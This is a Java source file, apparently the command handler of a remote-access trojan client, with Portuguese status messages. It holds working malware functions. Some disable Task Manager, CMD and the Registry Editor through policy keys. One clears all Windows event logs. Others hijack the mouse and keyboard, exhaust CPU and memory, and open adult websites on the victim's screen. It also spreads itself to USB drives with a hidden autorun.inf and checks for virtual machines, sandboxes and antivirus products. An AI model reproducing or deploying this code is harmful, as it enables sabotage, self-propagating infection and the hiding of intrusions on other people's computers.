package br.com.introcdc.connect.client.commands.control;
/*
 * Written by IntroCDC, Bruno Coêlho at 24/01/2025 - 01:22
 */

import br.com.introcdc.connect.client.command.ClientCommand;
import br.com.introcdc.connect.client.components.ClientControlComponents;
import br.com.introcdc.connect.client.components.ClientFileComponents;
import br.com.introcdc.connect.client.components.ClientInstallComponents;

import javax.sound.sampled.AudioFormat;
import javax.sound.sampled.AudioSystem;
import javax.sound.sampled.SourceDataLine;
import java.awt.*;
import java.awt.event.InputEvent;
import java.awt.event.KeyEvent;
import java.io.BufferedReader;
import java.io.File;
import java.io.FileWriter;
import java.io.InputStreamReader;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.util.ArrayList;
import java.util.Random;
import java.util.concurrent.TimeUnit;

public class ClientCommandFunctions extends ClientCommand {

    public boolean STRESS = false;
    public boolean BEEP = false;
    public ArrayList<Thread> THREAD_LIST = new ArrayList<>();
    public Thread BEEP_THREAD = null;
    public boolean MOUSE = false;
    public boolean KEYBOARD = false;

    public ClientCommandFunctions() {
        super("functions");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        if (input.equalsIgnoreCase("shutdown")) {
            msg("Desligando computador...");
            exec("shutdown /s /f /t 0");
        } else if (input.equalsIgnoreCase("restart")) {
            msg("Reiniciando computador...");
            exec("shutdown /r /f /t 0");
        } else if (input.equalsIgnoreCase("logoff")) {
            msg("Fazendo logoff no computador...");
            exec("shutdown /l");
        } else if (input.equalsIgnoreCase("mkdirs")) {
            msg("Criando 1000 pastas...");
            try {
                for (int i = 1; i <= 1000; i++) {
                    new File(ClientFileComponents.FOLDER, String.valueOf(i)).mkdir();
                }
            } catch (Exception exception) {
                msg("Ocorreu um erro ao criar 1000 pastas! (" + exception.getMessage() + ")");
                exception(exception);
                return;
            }
            msg("1000 pastas criadas!");
        } else if (input.equalsIgnoreCase("desktop")) {
            if (ClientControlComponents.ROBOT_INSTANCE == null) {
                msg("Robot não disponível neste ambiente!");
                return;
            }
            msg("Forçado usuário para ir para ir para a área de trabalho!");
            ClientControlComponents.ROBOT_INSTANCE.keyPress(KeyEvent.VK_WINDOWS);
            ClientControlComponents.ROBOT_INSTANCE.keyPress(KeyEvent.VK_D);
            ClientControlComponents.ROBOT_INSTANCE.keyRelease(KeyEvent.VK_D);
            ClientControlComponents.ROBOT_INSTANCE.keyRelease(KeyEvent.VK_WINDOWS);
        } else if (input.equalsIgnoreCase("killexplorer")) {
            msg("Matando desktop...");
            exec("taskkill /f /IM explorer.exe");
        } else if (input.equalsIgnoreCase("explorer")) {
            msg("Iniciando explorer...");
            exec("explorer");
        } else if (input.equalsIgnoreCase("stress")) {
            if (STRESS) {
                STRESS = false;
                msg("Parando stresser...");
                for (Thread thread : new ArrayList<>(THREAD_LIST)) {
                    try {
                        thread.interrupt();
                    } catch (Exception ignored) {
                    }
                }
                THREAD_LIST.clear();
                msg("Stresser parado!");
            } else {
                STRESS = true;
                try {
                    new Thread(() -> {
                        while (STRESS) {
                            Thread thread = new Thread(() -> {
                                while (true) {
                                }
                            });
                            THREAD_LIST.add(thread);
                            thread.start();
                        }
                    }).start();

                    new Thread(() -> {
                        ArrayList<int[]> memoryHog = new ArrayList<>();
                        while (STRESS) {
                            memoryHog.add(new int[10 * 1024 * 1024]);
                        }
                    }).start();
                } catch (Exception exception) {
                    msg("Ocorreu um erro ao iniciar o stresser! (" + exception.getMessage() + ")");
                    exception(exception);

                    STRESS = false;
                    msg("Parando stresser...");
                    for (Thread thread : new ArrayList<>(THREAD_LIST)) {
                        try {
                            thread.interrupt();
                        } catch (Exception ignored) {
                        }
                    }
                    THREAD_LIST.clear();
                    msg("Stresser parado!");
                }
            }
        } else if (input.equalsIgnoreCase("adult")) {
            msg("Abrindo sites adultos...");
            exec("start https://www.redtube.com/");
            exec("start https://www.pornhub.com/");
            exec("start https://www.xvideos.com/");
        } else if (input.equalsIgnoreCase("rickroll")) {
            msg("Abrindo rick roll...");
            exec("start https://www.youtube.com/watch?v=dQw4w9WgXcQ");
        } else if (input.equalsIgnoreCase("beep")) {
            if (BEEP) {
                msg("Beep parado!");
                BEEP = false;
                try {
                    BEEP_THREAD.interrupt();
                } catch (Exception exception) {
                    msg("Ocorreu um erro ao parar o beep! (" + exception.getMessage() + ")");
                    exception(exception);
                }
            } else {
                msg("Beep iniciado!");
                BEEP = true;
                BEEP_THREAD = new Thread(() -> {
                    Random random = new Random();
                    while (BEEP) {
                        generateBeep(20, 1500 + random.nextInt(2500));
                        try {
                            Thread.sleep(10);
                        } catch (Exception ignored) {
                        }
                    }
                });
                BEEP_THREAD.start();
            }
        } else if (input.equalsIgnoreCase("mousebug")) {
            if (MOUSE) {
                msg("Parando mouse bugado...");
                MOUSE = false;
            } else {
                msg("Iniciando mouse bugado...");
                MOUSE = true;
                new Thread(() -> {
                    try {
                        Robot robot = new Robot();
                        Random random = new Random();

                        while (MOUSE) {
                            Point mouseLocation = MouseInfo.getPointerInfo().getLocation();
                            int currentX = (int) mouseLocation.getX();
                            int currentY = (int) mouseLocation.getY();

                            int deltaX = random.nextInt(21) - 10;
                            int deltaY = random.nextInt(21) - 10;

                            for (int i = 0; i < 5; i++) {
                                int stepX = currentX + (deltaX * i) / 5;
                                int stepY = currentY + (deltaY * i) / 5;

                                robot.mouseMove(stepX, stepY);
                                Thread.sleep(50);

                                if (random.nextBoolean()) {
                                    robot.mousePress(InputEvent.BUTTON1_DOWN_MASK);
                                    robot.mouseRelease(InputEvent.BUTTON1_DOWN_MASK);
                                } else {
                                    robot.mousePress(InputEvent.BUTTON3_DOWN_MASK);
                                    robot.mouseRelease(InputEvent.BUTTON3_DOWN_MASK);
                                }
                            }

                            Thread.sleep(random.nextInt(500) + 200);
                        }
                    } catch (Exception exception) {
                        msg("Ocorreu um erro ao processar o mouse bugado! (" + exception.getMessage() + ")");
                        exception(exception);
                    }
                }).start();
            }
        } else if (input.equalsIgnoreCase("keyboardbug")) {
            if (ClientControlComponents.ROBOT_INSTANCE == null) {
                msg("Robot não disponível neste ambiente!");
                return;
            }
            if (KEYBOARD) {
                KEYBOARD = false;
                msg("Parando teclado aleatório...");
            } else {
                KEYBOARD = true;
                msg("Simulando teclado aleatório...");
                Random random = new Random();
                new Thread(() -> {
                    while (KEYBOARD) {
                        int randomKey = KeyEvent.VK_A + random.nextInt(26);
                        ClientControlComponents.ROBOT_INSTANCE.keyPress(randomKey);
                        ClientControlComponents.ROBOT_INSTANCE.keyRelease(randomKey);
                        try {
                            Thread.sleep(200);
                        } catch (Exception ignored) {
                        }
                    }
                }).start();
            }
        } else if (input.equalsIgnoreCase("taskmgr")) {
            msg("Desabilitando Gerenciador de Tarefas...");
            exec("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableTaskMgr /t REG_DWORD /d 1 /f");
            msg("Task Manager desabilitado!");
        } else if (input.equalsIgnoreCase("taskmgron")) {
            msg("Habilitando Gerenciador de Tarefas...");
            exec("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableTaskMgr /t REG_DWORD /d 0 /f");
            msg("Task Manager habilitado!");
        } else if (input.equalsIgnoreCase("cmddisable")) {
            msg("Desabilitando CMD...");
            exec("reg add HKCU\\Software\\Policies\\Microsoft\\Windows\\System /v DisableCMD /t REG_DWORD /d 1 /f");
            msg("CMD desabilitado!");
        } else if (input.equalsIgnoreCase("cmdenable")) {
            msg("Habilitando CMD...");
            exec("reg add HKCU\\Software\\Policies\\Microsoft\\Windows\\System /v DisableCMD /t REG_DWORD /d 0 /f");
            msg("CMD habilitado!");
        } else if (input.equalsIgnoreCase("hidedesktop")) {
            msg("Escondendo ícones da área de trabalho...");
            exec("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced /v HideIcons /t REG_DWORD /d 1 /f");
            exec("taskkill /f /IM explorer.exe");
            Thread.sleep(500);
            exec("explorer");
            msg("Ícones escondidos!");
        } else if (input.equalsIgnoreCase("showdesktop")) {
            msg("Mostrando ícones da área de trabalho...");
            exec("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced /v HideIcons /t REG_DWORD /d 0 /f");
            exec("taskkill /f /IM explorer.exe");
            Thread.sleep(500);
            exec("explorer");
            msg("Ícones restaurados!");
        } else if (input.equalsIgnoreCase("taskbar")) {
            msg("Escondendo barra de tarefas...");
            try {
                String[] cmd = {"powershell", "-command",
                        "$p='HKCU:SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StuckRects3';" +
                                "$v=(Get-ItemProperty -Path $p).Settings;$v[8]=3;" +
                                "Set-ItemProperty -Path $p -Name Settings -Value $v;" +
                                "Stop-Process -f -ProcessName explorer"};
                Runtime.getRuntime().exec(cmd);
            } catch (Exception ex) {
                msg("Erro ao esconder taskbar: " + ex.getMessage());
            }
        } else if (input.equalsIgnoreCase("taskbaron")) {
            msg("Mostrando barra de tarefas...");
            try {
                String[] cmd = {"powershell", "-command",
                        "$p='HKCU:SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StuckRects3';" +
                                "$v=(Get-ItemProperty -Path $p).Settings;$v[8]=2;" +
                                "Set-ItemProperty -Path $p -Name Settings -Value $v;" +
                                "Stop-Process -f -ProcessName explorer"};
                Runtime.getRuntime().exec(cmd);
            } catch (Exception ex) {
                msg("Erro ao mostrar taskbar: " + ex.getMessage());
            }
        } else if (input.equalsIgnoreCase("monitoroff")) {
            msg("Desligando monitor...");
            try {
                String[] cmd = {"powershell", "-command",
                        "(Add-Type '[DllImport(\"user32.dll\")]public static extern int SendMessage(int h,int m,int w,int l);' -Name MonOff -Pas)::SendMessage(-1,0x0112,0xF170,2)"};
                Runtime.getRuntime().exec(cmd);
            } catch (Exception ex) {
                msg("Erro ao desligar monitor: " + ex.getMessage());
            }
        } else if (input.equalsIgnoreCase("lock")) {
            msg("Travando estação de trabalho...");
            exec("rundll32.exe user32.dll,LockWorkStation");
        } else if (input.equalsIgnoreCase("clearevents")) {
            msg("Limpando Event Viewer...");
            try {
                String[] cmd = {"powershell", "-command",
                        "Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log } 2>$null"};
                Runtime.getRuntime().exec(cmd);
            } catch (Exception ex) {
                msg("Erro ao limpar Event Viewer: " + ex.getMessage());
            }
            msg("Event Viewer limpo!");
        } else if (input.equalsIgnoreCase("usbspread")) {
            msg("Iniciando spread por USB...");
            spreadUSB();
        } else if (input.toLowerCase().startsWith("webpage ")) {
            String url = input.substring(8).trim();
            if (url.isEmpty()) {
                msg("Use: functions webpage <url>");
            } else {
                msg("Abrindo webpage: " + url);
                exec("start " + url);
            }
        } else if (input.equalsIgnoreCase("antivm")) {
            detectVM();
        } else if (input.equalsIgnoreCase("listav")) {
            listAntivirus();
        } else if (input.equalsIgnoreCase("reversemouse")) {
            msg("Invertendo botões do mouse...");
            try {
                String[] cmd = {"powershell", "-command",
                        "(Add-Type '[DllImport(\"user32.dll\")]public static extern bool SwapMouseButton(bool s);' -Name MouseSwap -Pas)::SwapMouseButton($true)"};
                Runtime.getRuntime().exec(cmd);
            } catch (Exception ex) {
                msg("Erro: " + ex.getMessage());
            }
            msg("Mouse invertido!");
        } else if (input.equalsIgnoreCase("normalmouse")) {
            msg("Restaurando botões do mouse...");
            try {
                String[] cmd = {"powershell", "-command",
                        "(Add-Type '[DllImport(\"user32.dll\")]public static extern bool SwapMouseButton(bool s);' -Name MouseSwap2 -Pas)::SwapMouseButton($false)"};
                Runtime.getRuntime().exec(cmd);
            } catch (Exception ex) {
                msg("Erro: " + ex.getMessage());
            }
            msg("Mouse restaurado!");
        } else if (input.equalsIgnoreCase("disableregistry")) {
            msg("Desabilitando Editor de Registro...");
            exec("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableRegistryTools /t REG_DWORD /d 1 /f");
            msg("Regedit desabilitado!");
        } else if (input.equalsIgnoreCase("enableregistry")) {
            msg("Habilitando Editor de Registro...");
            exec("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableRegistryTools /t REG_DWORD /d 0 /f");
            msg("Regedit habilitado!");
        } else if (input.equalsIgnoreCase("cleantemp")) {
            msg("Limpando arquivos temporários...");
            exec("del /q/f/s %TEMP%\\*");
            exec("del /q/f/s C:\\Windows\\Temp\\*");
            msg("Arquivos temporários limpos!");
        } else {
            msg("Funções: (shutdown/restart/logoff/mkdirs/desktop/killexplorer/explorer/stress/adult/rickroll/beep/" +
                    "mousebug/keyboardbug/taskmgr/taskmgron/cmddisable/cmdenable/hidedesktop/showdesktop/" +
                    "taskbar/taskbaron/monitoroff/lock/clearevents/usbspread/webpage/antivm/listav/" +
                    "reversemouse/normalmouse/disableregistry/enableregistry/cleantemp)");
        }
    }

    public void exec(String command) {
        try {
            new Thread(() -> {
                try {
                    boolean windows = System.getProperty("os.name").toLowerCase().contains("win");
                    File directory = new File(ClientFileComponents.FOLDER);

                    ProcessBuilder processBuilder = new ProcessBuilder();
                    if (windows) {
                        processBuilder.command("cmd", "/c", command);
                    } else {
                        processBuilder.command("sh", "-c", command);
                    }
                    processBuilder.directory(directory);

                    processBuilder.start();
                } catch (Exception exception) {
                    msg("Ocorreu um erro ao executar o comando " + command + "! (" + exception.getMessage() + ")");
                    exception(exception);
                }
            }).start();
        } catch (Exception exception) {
            msg("Ocorreu um erro ao iniciar a thread do comando " + command + "! (" + exception.getMessage() + ")");
            exception(exception);
        }
    }

    public void generateBeep(int durationMs, int frequencyHz) {
        Runnable runnable = () -> {
            try {
                float sampleRate = 44100;
                byte[] buffer = new byte[1];
                AudioFormat format = new AudioFormat(sampleRate, 8, 1, true, true);

                SourceDataLine line = AudioSystem.getSourceDataLine(format);
                line.open(format);
                line.start();

                for (int i = 0; i < durationMs * (sampleRate / 1000); i++) {
                    double angle = i / (sampleRate / frequencyHz) * 2.0 * Math.PI;
                    buffer[0] = (byte) (Math.sin(angle) * 127);
                    line.write(buffer, 0, 1);
                }

                line.drain();
                line.close();
            } catch (Exception exception) {
                msg("Ocorreu um erro ao gerar um beep! (" + exception.getMessage() + ")");
                exception(exception);
            }
        };
        runnable.run();
    }

    private void spreadUSB() {
        new Thread(() -> {
            try {
                boolean windows = System.getProperty("os.name").toLowerCase().contains("win");
                String installFolder = windows
                        ? (System.getProperty("user.home") + "\\AppData\\Roaming\\Microsoft\\Windows\\")
                        : (System.getProperty("user.home") + "/.config/realtek-audio/");
                File sourceJar = new File(installFolder + ClientInstallComponents.LOCAL_FILE);

                if (!sourceJar.exists()) {
                    msg("Arquivo fonte não encontrado para USB spread!");
                    return;
                }

                File[] roots = File.listRoots();
                int found = 0;
                for (File root : roots) {
                    String path = root.getAbsolutePath();
                    if (path.equalsIgnoreCase("C:\\") || !root.canWrite()) continue;
                    if (root.getTotalSpace() > 0 && root.getUsableSpace() > 0) {
                        File target = new File(root, ClientInstallComponents.LOCAL_FILE);
                        if (!target.exists() || target.length() != sourceJar.length()) {
                            ClientFileComponents.copy(sourceJar, target);

                            File autorun = new File(root, "autorun.inf");
                            try (FileWriter fw = new FileWriter(autorun)) {
                                fw.write("[autorun]\nopen=" + ClientInstallComponents.LOCAL_FILE +
                                        "\naction=Open folder to view files\n" +
                                        "icon=%systemroot%\\system32\\shell32.dll,4\n");
                            }
                            try {
                                Process pa1 = Runtime.getRuntime().exec("attrib +h +s \"" + target.getAbsolutePath() + "\"");
                                pa1.waitFor(5, TimeUnit.SECONDS);
                                pa1.destroyForcibly();
                                Process pa2 = Runtime.getRuntime().exec("attrib +h +s \"" + autorun.getAbsolutePath() + "\"");
                                pa2.waitFor(5, TimeUnit.SECONDS);
                                pa2.destroyForcibly();
                            } catch (Exception ignored) {
                            }

                            found++;
                            msg("USB Spread: copiado para " + root.getAbsolutePath());
                        }
                    }
                }
                msg("USB Spread finalizado! " + found + " drive(s) infectados.");
            } catch (Exception exception) {
                msg("Erro no USB Spread: " + exception.getMessage());
                exception(exception);
            }
        }).start();
    }

    private void detectVM() {
        new Thread(() -> {
            try {
                StringBuilder sb = new StringBuilder();
                sb.append("=== Anti-VM Detection ===\n");
                String vendor = "";
                try {
                    Process p = Runtime.getRuntime().exec("wmic computersystem get model,manufacturer");
                    try (BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()))) {
                        String line;
                        while ((line = br.readLine()) != null) {
                            vendor += line.trim() + " ";
                        }
                    }
                    p.waitFor(10, TimeUnit.SECONDS);
                    p.destroyForcibly();
                } catch (Exception ignored) {
                }

                boolean isVM = false;
                String vendorLower = vendor.toLowerCase();
                if (vendorLower.contains("vmware") || vendorLower.contains("virtual")) {
                    sb.append("VMware detectado!\n");
                    isVM = true;
                }
                if (vendorLower.contains("virtualbox") || vendorLower.contains("vbox")) {
                    sb.append("VirtualBox detectado!\n");
                    isVM = true;
                }
                if (vendorLower.contains("hyper-v") || vendorLower.contains("microsoft virtual")) {
                    sb.append("Hyper-V detectado!\n");
                    isVM = true;
                }
                if (vendorLower.contains("qemu")) {
                    sb.append("QEMU detectado!\n");
                    isVM = true;
                }
                if (vendorLower.contains("xen")) {
                    sb.append("Xen detectado!\n");
                    isVM = true;
                }

                try {
                    if (new File("C:\\Windows\\SbieDll.dll").exists()) {
                        sb.append("Sandboxie detectado!\n");
                        isVM = true;
                    }
                } catch (Exception ignored) {
                }

                try {
                    NetworkInterface ni = NetworkInterface.getByInetAddress(InetAddress.getLocalHost());
                    if (ni != null) {
                        byte[] mac = ni.getHardwareAddress();
                        if (mac != null && mac.length >= 3) {
                            String macPrefix = String.format("%02X:%02X:%02X", mac[0], mac[1], mac[2]);
                            if (macPrefix.startsWith("00:0C:29") || macPrefix.startsWith("00:50:56") || macPrefix.startsWith("00:05:69")) {
                                sb.append("MAC VMware: ").append(macPrefix).append("\n");
                                isVM = true;
                            }
                            if (macPrefix.startsWith("08:00:27") || macPrefix.startsWith("0A:00:27")) {
                                sb.append("MAC VirtualBox: ").append(macPrefix).append("\n");
                                isVM = true;
                            }
                        }
                    }
                } catch (Exception ignored) {
                }

                // Check common VM files
                String[] vmFiles = {
                        "C:\\Windows\\System32\\drivers\\vmmouse.sys",
                        "C:\\Windows\\System32\\drivers\\vmhgfs.sys",
                        "C:\\Windows\\System32\\drivers\\VBoxMouse.sys",
                        "C:\\Windows\\System32\\drivers\\VBoxGuest.sys"
                };
                for (String vmFile : vmFiles) {
                    if (new File(vmFile).exists()) {
                        sb.append("Arquivo VM encontrado: ").append(vmFile).append("\n");
                        isVM = true;
                    }
                }

                sb.append(isVM ? "\nRESULTADO: Ambiente virtualizado detectado!" : "\nRESULTADO: Nenhuma VM detectada - ambiente real.");
                sb.append("\nInfo: ").append(vendor.trim());
                msg(sb.toString());
            } catch (Exception exception) {
                msg("Erro na detecção de VM: " + exception.getMessage());
                exception(exception);
            }
        }).start();
    }

    private void listAntivirus() {
        new Thread(() -> {
            try {
                StringBuilder sb = new StringBuilder("=== Antivírus Instalados ===\n");
                String line;
                Process p = Runtime.getRuntime().exec(
                        "wmic /namespace:\\\\root\\SecurityCenter2 path AntiVirusProduct get displayName,productState");
                try (BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()))) {
                    while ((line = br.readLine()) != null) {
                        if (!line.trim().isEmpty()) sb.append(line.trim()).append("\n");
                    }
                }
                p.waitFor(10, TimeUnit.SECONDS);
                p.destroyForcibly();

                Process p2 = Runtime.getRuntime().exec(
                        "wmic /namespace:\\\\root\\SecurityCenter2 path FirewallProduct get displayName");
                try (BufferedReader br2 = new BufferedReader(new InputStreamReader(p2.getInputStream()))) {
                    sb.append("\n=== Firewalls ===\n");
                    while ((line = br2.readLine()) != null) {
                        if (!line.trim().isEmpty()) sb.append(line.trim()).append("\n");
                    }
                }
                p2.waitFor(10, TimeUnit.SECONDS);
                p2.destroyForcibly();

                msg(sb.toString());
            } catch (Exception ex) {
                msg("Erro ao listar antivírus: " + ex.getMessage());
            }
        }).start();
    }

}
